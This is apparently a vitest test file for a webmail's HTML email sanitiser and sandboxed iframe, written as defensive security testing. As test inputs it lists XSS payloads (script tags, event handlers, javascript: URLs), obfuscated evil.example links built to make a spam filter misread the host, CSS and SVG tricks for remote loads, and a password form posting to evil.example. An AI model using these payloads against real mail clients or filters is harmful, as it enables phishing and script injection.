/**
 * Adversarial coverage for the text/html body path.
 *
 * The body is attacker-controlled: anyone can email it. Defence is in two
 * layers — DOMPurify, then the sandboxed CSP iframe it is mounted in.
 * Both are asserted here, because each is load-bearing for a different
 * class: DOMPurify for script execution, the frame for layout, forms and
 * remote loads (which survive sanitisation by design).
 */
import { describe, it, expect } from "vitest";
import { sanitizeTextHtml, ExternalImageOptions } from "./text_html";
import { XLINK_NAMESPACE } from "./utils";

/** The nodes shown, as HTML. */
const renderTextHtml = (...args: Parameters<typeof sanitizeTextHtml>): string => {
  const fragment = sanitizeTextHtml(...args);
  if (!fragment) return "";
  const container = fragment.ownerDocument.createElement("div");
  container.append(fragment);
  return container.innerHTML;
};

const render = (html: string) => renderTextHtml(html, new Map());

const renderWithImages = (html: string, overrides: Partial<ExternalImageOptions> = {}) =>
  renderTextHtml(html, new Map(), {
    canDisplayExternalImages: true,
    displayExternalImages: true,
    onExternalImageDetected: () => {},
    getProxiedUrl: (url) => `/proxy?url=${encodeURIComponent(url)}`,
    ...overrides,
  });

describe("layer 1 — sanitiser blocks script execution", () => {
  it.each([
    ["script tag", `<script>alert(1)</script>`],
    ["img onerror", `<img src=x onerror=alert(1)>`],
    ["svg onload", `<svg onload=alert(1)>`],
    ["input autofocus onfocus", `<input autofocus onfocus=alert(1)>`],
    ["iframe srcdoc", `<iframe srcdoc="<script>alert(1)</script>"></iframe>`],
    ["object data", `<object data="//evil.example/x"></object>`],
    ["embed", `<embed src="//evil.example/x">`],
  ])("neutralises %s", (_label, payload) => {
    const out = render(payload);
    expect(out).not.toMatch(/<script/i);
    expect(out).not.toMatch(/\son(error|load|focus|click)\s*=/i);
    expect(out).not.toMatch(/<i?frame|<object|<embed/i);
  });

  it.each([
    ["javascript:", `<a href="javascript:alert(1)">x</a>`],
    ["data:text/html", `<a href="data:text/html,<script>alert(1)</script>">x</a>`],
    ["vbscript:", `<a href="vbscript:msgbox(1)">x</a>`],
  ])("strips dangerous URL scheme %s", (_label, payload) => {
    expect(render(payload)).not.toMatch(/javascript:|vbscript:|data:text\/html/i);
  });

  it("forces safe rel/target on links", () => {
    const out = render(`<a href="https://example.com">x</a>`);
    expect(out).toContain('rel="noopener noreferrer"');
    expect(out).toContain('target="_blank"');
  });

  it.each([
    ["an image map area", `<img src="map.png" usemap="#m" width="99" height="99"><map name="m"><area shape="default" href="https://evil.example" target="_top"></map>`],
    ["an SVG anchor", `<svg><a href="https://evil.example" target="_top"><text>x</text></a></svg>`],
    ["a legacy SVG anchor", `<svg><a xlink:href="https://evil.example" target="_top"><text>x</text></a></svg>`],
    ["an in-page anchor", `<a href="#part" target="_top">x</a>`],
  ])("opens %s in a new tab, whatever target the message sets", (_label, payload) => {
    const out = render(payload);
    expect(out).not.toMatch(/_top/);
    expect(out).toContain('target="_blank"');
    expect(out).toContain('rel="noopener noreferrer"');
  });

  it.each([
    ["<math>", `<math href="https://evil.example"><mi>x</mi></math>`],
    ["<mrow>", `<math><mrow href="https://evil.example"><mi>x</mi></mrow></math>`],
    ["<mi>", `<math><mi href="https://evil.example">x</mi></math>`],
    ["<mtext>", `<math><mtext href="https://evil.example">Verify</mtext></math>`],
    ["<mi> with xlink:href", `<math><mi xlink:href="https://evil.example">x</mi></math>`],
  ])("keeps a MathML %s but not its link, which would navigate the frame itself", (_label, payload) => {
    const out = render(payload);
    expect(out).toMatch(/<math/);
    expect(out).not.toMatch(/href|evil\.example/);
  });

  it.each([
    "//evil.example/",
    "\\\\evil.example/",
    "/\\evil.example/",
    "\\/evil.example/",
    " //evil.example/",
    "\t//evil.example/",
    "/\t/evil.example/",
    "\u0001//evil.example/",
    "/path",
    "path/x",
    "1http://evil.example/",
    "",
    // Written so that a browser opens evil.example and rspamd reads no URL.
    "https://evil.example:",
    "https://evil.example:/x",
    "https:\\\\evil.example:?x",
    "https://u@evil.example:#x",
    "https://:@evil.example/",
    "https://:p@evil.example/",
    "https://%3Ap@evil.example/",
    "https://-x.evil.example/",
    "https://u@-x.evil.example/",
    "https://.evil.example/",
    "https://evil.example\u00ad:8080/",
    "https://ev\u200bil.example:8080/",
    "https://evil\uff0eexample:8080/",
    "https://evil%2eexample:8080/",
    "https://evil\uff0f@evil.example/",
    // rspamd reads another host.
    "https://a'x.evil.example/",
    "https://a(x.evil.example/",
    "https://a+x.evil.example/",
    "https://a{x.evil.example/",
    // Without two slashes, browsers open a path of the app.
    "https:evil.example",
    "HTTP:/evil.example/x",
    "https:\\evil.example/x",
    "https:\n/evil.example/x",
    "ftp:evil.example",
    // Opens nothing.
    "https://",
    "https://evil.example:99999/",
    "https://evil.example:0/",
    "https://evil.example:00",
  ])("drops a link rspamd reads no host of, or another: %j", (href) => {
    for (const payload of [
      `<a href="${href}">x</a>`,
      `<map name="m"><area href="${href}"></map>`,
      `<svg><a href="${href}"><text>x</text></a></svg>`,
      `<svg><a xlink:href="${href}"><text>x</text></a></svg>`,
    ]) {
      const fragment = sanitizeTextHtml(payload, new Map())!;
      const elements = Array.from(fragment.querySelectorAll("*"));
      expect(elements.some((e) => e.hasAttribute("href") || e.hasAttributeNS(XLINK_NAMESPACE, "href")), payload)
        .toBe(false);
    }
  });

  // rspamd 4.3.4 decodes none of these entities, browsers do.
  it.each([
    "https://a.b&#X2Ex.example/x",
    "https://&#97&#46x.example/x",
    "https://&u@a.b&#46x.example/x",
    "https:/&#X2Fx.example/x",
    "http&#X3A//x.example/x",
    "https:/\n/a&#X2Ex.example/x",
    "https://a&#X2E&#120;.example/x",
    "https://a&#X0Dx.example/x",
    "https://a.b&#65&#46;example/x",
    "https://a.exampl&#101&#47x",
    "https://&#97&period;example/x",
    "https://a.b&#35&.example/x",
    "https://a.b&#47&.example/x",
    "https://a&#X2Eb.example/x",
  ])("drops a link with an entity rspamd does not decode: %j", (href) => {
    const fragment = sanitizeTextHtml(
      `<a href="${href}">x</a><svg><a xlink:href="${href}"><text>x</text></a></svg>`, new Map())!;
    expect(fragment.querySelector("a")!.hasAttribute("href")).toBe(false);
    expect(fragment.querySelector("svg a")!.hasAttributeNS(XLINK_NAMESPACE, "href")).toBe(false);
  });

  it.each([
    ["https://a&#46x.example/x", "https://a.x.example/x"],
    ["https://a&#x2Ex.example/x", "https://a.x.example/x"],
    ["https://a&#X2E;x.example/x", "https://a.x.example/x"],
    ["https://a.example/?a=1&b=2&#38c=3", "https://a.example/?a=1&b=2&c=3"],
  ])("keeps a link whose host rspamd decodes: %j", (sent, href) => {
    const fragment = sanitizeTextHtml(`<p>Q&A&#39s</p><a href="${sent}">x</a>`, new Map())!;
    expect(fragment.querySelector("a")!.getAttribute("href")).toBe(href);
  });

  it("drops the links of a message with too many entities rspamd does not decode", () => {
    const text = Array.from({ length: 30 }, (_, i) => `&#X41x${i} `).join("");
    const fragment = sanitizeTextHtml(`${text}<a href="https://a.example/">x</a>`, new Map())!;
    expect(fragment.querySelector("a")!.hasAttribute("href")).toBe(false);
  });

  it("checks a link full of \"%\" in linear time", () => {
    const start = performance.now();
    sanitizeTextHtml(`<a href="https://${"%".repeat(100_000)}@evil.example/">x</a>`, new Map());
    expect(performance.now() - start).toBeLessThan(1000);
  });

  it.each([
    "https://a.example/", " https://a.example/", "\nhttps://a.example/", "HTTPS://a.example/",
    "mailto:a@b.example", "tel:+331", "#part", " #part",
    "https://a.example:8080/", "https://a.example:080/", "https://u:p@a.example/", "https://a_b.example./", "http:\\\\a.example\\x", "http:///a.example",
    "https://bücher.example:8080/", "https://xn--bcher-kva.example/", "http://192.0.2.1/", "https://[2001:db8::1]:8080/",
    "https://localhost/x:y@z", "https://a.example/x:", "https://a.example?u=https://-b.example:",
  ])("keeps a link rspamd reads, or a fragment: %j", (href) => {
    const fragment = sanitizeTextHtml(`<a href="${href}">x</a><svg><a xlink:href="${href}"><text>x</text></a></svg>`, new Map())!;
    // DOMPurify trims attribute values.
    expect(fragment.querySelector("a")!.getAttribute("href")).toBe(href.trim());
    expect(fragment.querySelector("svg a")!.getAttributeNS(XLINK_NAMESPACE, "href")).toBe(href.trim());
  });

  it("drops tracking pixels", () => {
    expect(render(`<img src="https://e.example/p.gif" width="1" height="1">`))
      .not.toMatch(/<img/i);
    expect(render(`<img src="https://e.example/p.gif" style="display:none">`))
      .not.toMatch(/<img/i);
  });
});

describe("layer 1 — remote images only load through the proxy", () => {
  it("drops srcset so the browser cannot pick a non-proxied candidate", () => {
    const out = renderWithImages(
      `<img src="https://e.example/a.png" srcset="https://evil.example/t.png 2x" sizes="50vw" width="99" height="99">`
    );
    expect(out).not.toMatch(/srcset|sizes|evil\.example/i);
    expect(out).toContain(`src="/proxy?url=${encodeURIComponent("https://e.example/a.png")}"`);
  });

  it("falls back on the first srcset candidate when there is no src", () => {
    const out = renderWithImages(
      `<img srcset="https://e.example/a,b.png 1x, https://e.example/c.png 2x" width="99" height="99">`
    );
    expect(out).not.toMatch(/srcset/i);
    expect(out).toContain(`src="/proxy?url=${encodeURIComponent("https://e.example/a,b.png")}"`);
  });

  it("drops a srcset-only image when external images are not displayed", () => {
    expect(renderWithImages(
      `<img srcset="https://evil.example/t.png 1x" width="99" height="99">`,
      { displayExternalImages: false },
    )).not.toMatch(/<img|evil\.example/i);
  });

  it("renders the <img> fallback of a <picture> instead of its sources", () => {
    const out = renderWithImages(
      `<picture><source srcset="https://evil.example/t.webp" type="image/webp"><img src="https://e.example/a.png" width="99" height="99"></picture>`
    );
    expect(out).not.toMatch(/<source|evil\.example/i);
    expect(out).toContain(`src="/proxy?url=${encodeURIComponent("https://e.example/a.png")}"`);
  });

  it("drops the image when it cannot be proxied", () => {
    expect(renderWithImages(
      `<img src="https://e.example/a.png" width="99" height="99">`,
      { getProxiedUrl: () => null },
    )).not.toMatch(/<img/i);
  });

  it.each(["HTTPS://e.example/a.png", " https://e.example/a.png", "ht\ntps://e.example/a.png"])(
    "asks for consent for %j as the browser reads it", (src) => {
      const html = `<img src="${src}" width="99" height="99">`;
      expect(renderWithImages(html, { displayExternalImages: false })).not.toMatch(/<img/i);
      expect(renderWithImages(html).toLowerCase()).toContain(`src="/proxy?url=${encodeURIComponent("https://e.example/a.png")}"`.toLowerCase());
    });

  // The URLs of the app: in the mobile app, the first one fetches any other.
  it.each([
    "/_capacitor_http_interceptor_?u=https://evil.example/p.gif", "//evil.example/p.gif", "\\\\evil.example\\p.gif",
    "p.gif", "httpfoo", "blob:https://app.example/1",
  ])("keeps no image at %j, but its text", (src) => {
    const out = renderWithImages(`<img src="${src}" alt="Logo" width="99" height="99">`);
    expect(out).not.toMatch(/src=/i);
    expect(out).toContain('alt="Logo"');
  });

  it("keeps the inline images", () => {
    const image = 'width="99" height="99"';
    expect(renderWithImages(`<img src="data:image/png;base64,iVBO" ${image}>`)).toContain('src="data:image/png;base64,iVBO"');
    expect(renderTextHtml(`<img src="cid:a@b" ${image}><img src="CID:c" ${image}>`, new Map([["a@b", "/blob/1"], ["c", "/blob/2"]])))
      .toMatch(/src="\/blob\/1".*src="\/blob\/2"/);
  });

  const APP_URL = "/_capacitor_http_interceptor_?u=https://evil.example/p.gif";
  it.each([
    `<table background="${APP_URL}"><tr><td background="${APP_URL}">x</td></tr></table>`,
    `<input type="image" src="${APP_URL}">`,
    `<div style="background:url(${APP_URL})">x</div>`,
    `<div style="background:u\\72l('${APP_URL}')">x</div>`,
    `<style>p{background:url(${APP_URL})}</style><p>x</p>`,
    `<svg><image href="${APP_URL}"/><image xlink:href="https://localhost${APP_URL}"/></svg>`,
    `<svg><rect fill="url(${APP_URL})" filter="url(${APP_URL}#f)"/></svg>`,
    `<svg><style>rect{fill:url(${APP_URL})}</style><rect/></svg>`,
    `<svg><style>rect{fill:u<g>x</g>rl(${APP_URL})}</style><rect/></svg>`,
    `<svg><style>rect{fill:<foreignObject><p>url(${APP_URL})</p></foreignObject>}</style><rect/></svg>`,
    // Elements DOMPurify drops, their text moving up into the style.
    `<svg><style>rect{fill:<foo>url(${APP_URL})</foo>}</style><rect/></svg>`,
    `<svg><style>rect{fill:ur<foo>l(${APP_URL})</foo>}</style><rect/></svg>`,
    `<svg><style>rect{fill:<foo>u<bar>rl(</bar></foo>${APP_URL})}</style><rect/></svg>`,
  ])("keeps no loaded URL in %s", (html) => {
    expect(renderWithImages(`<p>before</p>${html}`)).not.toMatch(/evil\.example/i);
  });

  it("shows nothing of a content with no body", () => {
    expect(sanitizeTextHtml("<frameset></frameset>", new Map())).toBeNull();
  });

  it("keeps what loads nothing", () => {
    for (const html of [
      `<div style="background: url(data:image/gif;base64,R0lG)">x</div>`,
      `<svg><rect fill="url(#g)"></rect></svg>`,
      `<p>before</p><style>p{color:red}</style>`,
    ]) {
      expect(renderWithImages(html)).toBe(html);
    }
    expect(renderWithImages(`<svg><a href="https://e.example/">x</a></svg>`)).toContain('href="https://e.example/"');
  });
});

describe("layer 2 — the frame contains what the sanitiser lets through", () => {
  /**
   * These payloads survive DOMPurify on purpose: a message may legitimately
   * use inline styles, and stripping every layout property would mangle
   * ordinary mail. They are contained by the iframe instead — `position:
   * fixed` resolves against the iframe viewport, and forms cannot submit
   * without `allow-forms`.
   *
   * Asserted so that if anyone moves this body out of the frame, or
   * loosens the sandbox/CSP, these become live vulnerabilities and this
   * test says so.
   */
  it("documents that layout and form markup do survive sanitisation", () => {
    expect(render(`<div style="position:fixed;top:0">x</div>`)).toMatch(/position/i);
    expect(render(`<form action="//evil.example"><input name="pw"></form>`)).toMatch(/<input/i);
  });

  it("the mount is a sandboxed iframe that cannot run scripts, submit forms or navigate the app", async () => {
    const src = await import("fs").then((fs) =>
      fs.readFileSync(
        "src/features/layouts/components/thread-view/components/thread-message/thread-message-body.tsx",
        "utf8"
      )
    );
    const sandbox = src.match(/sandbox="([^"]+)"/)?.[1] ?? "";
    expect(sandbox).not.toContain("allow-scripts");
    expect(sandbox).not.toContain("allow-forms");
    // A link of the message must never replace the webmail in its own tab.
    expect(sandbox).not.toContain("allow-top-navigation");
    expect(src).toMatch(/srcDoc=\{wrappedHtml\}/);
  });

  it("the frame CSP forbids scripts and non-proxied remote loads", async () => {
    const src = await import("fs").then((fs) =>
      fs.readFileSync(
        "src/features/layouts/components/thread-view/components/thread-message/thread-message-body.tsx",
        "utf8"
      )
    );
    expect(src).toMatch(/"script-src 'none'"/);
    expect(src).toMatch(/"default-src 'none'"/);
    expect(src).toMatch(/"connect-src 'none'"/);
    // Remote images only via our own origin/API.
    expect(src).toMatch(/img-src 'self' data: \$\{getApiOrigin\(\)\}/);
  });
});
